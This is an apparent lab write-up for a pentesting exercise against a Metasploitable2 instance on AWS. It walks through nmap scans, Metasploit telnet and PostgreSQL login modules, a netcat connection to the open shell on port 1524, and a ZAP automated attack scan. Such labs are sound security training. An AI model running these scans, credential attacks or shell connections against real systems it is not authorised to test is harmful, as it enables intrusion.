## Problem Statement
- Setup a Vulnerable server for Testing and get the public ip for testing.
- Setup nmap, metasploit and Zap on your local system.
- Run the namp scan against the server ip and analyze the results.
- Find the Vulnerable Ports and use metasploit to perform pen-test on that server

## Solution
# Setting up lab for pentesting:

To setup lab launch an EC2 instance of metasploitable2 you can get the public image of Metasploitable 2 Ubuntu on AWS.
Launch instance from that AMI with basic configuration.
Go to EC2 dashboard click on instances find the metasploitable2 running instance and copy the public IP from the description

# Setup for Attacker machine
## Installing nmap
```shell
sudo apt-get update
sudo apt-get install nmap
nmap --version
```

![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/nmap0.png)

## Installing Metasploit
```shell
curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > msfinstall
chmod 755 msfinstall
./msfinstall
msfconsole
```

![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/msf0.png)

Create a new database and continue.

## Installing Zap
* Go to https://www.zaproxy.org/download/
* Select OS (Linux in my case) and click on download
* Save the the file on desired location
* Got to the location where the zap is downloaded
* Give execute permission to the zap file and execute the script.
```shell
chmod u+x ZAP_2_11_1_unix.sh
sudo ./ZAP_2_11_1_unix.sh
```
* Installer will pop up just proceed next , choose the desired location and click on finish in the ending 
![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/zap1.png)

## Starting Penetration test on aws instance:

1. Let's Start From basic scan:

``` shell
nmap <ip of target host>
```
![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/nmap1.png)

2. now lets add more option with nmap to get more information 

```shell
nmap -A <ip of target host>
```

![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/nmap2.png)

3. Let's start exploiting some services

 * Port 23 telnet
```shell
msfconsole
use auxiliary/scanner/telnet/telnet_version
show options
set RHOSTS <target ip address>
exploit
```

![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/msf1.png)

```shell
telnet 3.87.238.93 23
```
![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/telnet.png) 

 * Port 5432 PostgreSQL
   To find login details of postgreSQL 
```shell
msfconsole
use auxiliary/scanner/postgres/postgres_login
show options
set RHOSTS <target ip address>
run
```

![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/msf2.png)

 * Port 1524 Shell running
 You Can use netcat for the access to the shell.
 netcat is mostly pre-installed on linux systems. 
```shell
nc <Target ip> 1524
```

![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/nc.png)

4. Testing With ZAP
```shell
zap.sh
```

![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/zap1.png)
* Click on Automated Scan.
![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/zap2.png)
* Type The URL to attack and turn on both check boxes and Click on Attack.
![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/zap3.png)
* On The left side under sites you will see the target url click on that.
* Here you will get the list of files and pages of website.
![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/zap4.png)
* On bottom right tab you will see alert tab click on that
* Here you will find all the alerts and their details
![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/zap5.png)
* After the completion of active scan Click on Report -> Generate HTML Report
* Select the Location where you want to save this file.
![](https://github.com/manishjesani1/DevSecOps/wiki/images/lab5/zap6.png) 
* Open the generated HTML report and you will see the results.
